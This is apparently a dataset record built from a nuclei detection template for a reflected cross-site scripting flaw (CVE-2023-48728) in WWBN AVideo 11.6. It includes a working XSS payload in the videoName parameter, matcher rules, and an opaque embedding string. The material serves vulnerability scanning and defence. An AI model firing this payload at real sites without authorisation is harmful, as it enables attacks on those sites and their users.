# Slot: e2403cf5eafd69be
## Domain
security/nuclei/medium

## Invariant
WWBN AVideo 11.6 - Cross-Site Scripting

## Context
tags: cve, cve2023, avideo, xss, vkev, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2023/CVE-2023-48728.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/objects/functiongetOpenGraph.php?videoName=123+--><script>alert(document.domain)</script>']

## Gate
- dsl part=body values=['contains_all(body, "<script>alert(document.domain)</script>", "OpenGraph no video")', 'status_code == 200 || status_code == 500', 'contains(header, "text/html")'] cond=and

## Embedding
5ub19BX18//jDwr5FA4A+PYBBQcQBQvj7hQJ+wHB+uX9AQgK+gH8FA8K+gv18/sKBA8H8PwPCPcGEPUFABLMHA0c/+zuAPUCCREFCQHu/vfuAwUDAgX/GxoP9ecoA+v6IPP1fwAH7u8Y9efo+P3/AxviBu/6AAT+CPEPBwAIBhf3D/kE/wn3Ef35CvkF/wX1ABnvFP30+xfgC+0UDP73/AH5+B4O2/AVAfX49xb9/PkDGgMO8ffuGAj3+/gLEfzx+Q4REvX4DuQwF/315gb38gv97P4K/uz+9yIZB/UG7oH68gfy7w8F/Q0SIO/R+wgf2PYJ9Pnn+wkDJwIR6w0GGd0AEAMVAfXv/APiDvD09wf6BhPzGQMK8gD6Bhj08vYKAg/zKvj9GvkIBgf08PUNDPX7Cv8b+AcSC/fn7fQN9pn4FA3/+wvd6AfwEP3++xQZ+wv6+PFBFfj1+hEFDO/5EgIJFgMREQXu/f0D/fYEAgv6DQX9+wsFDev4DxDp/w/s

## Metadata
- source: marked
- severity: medium
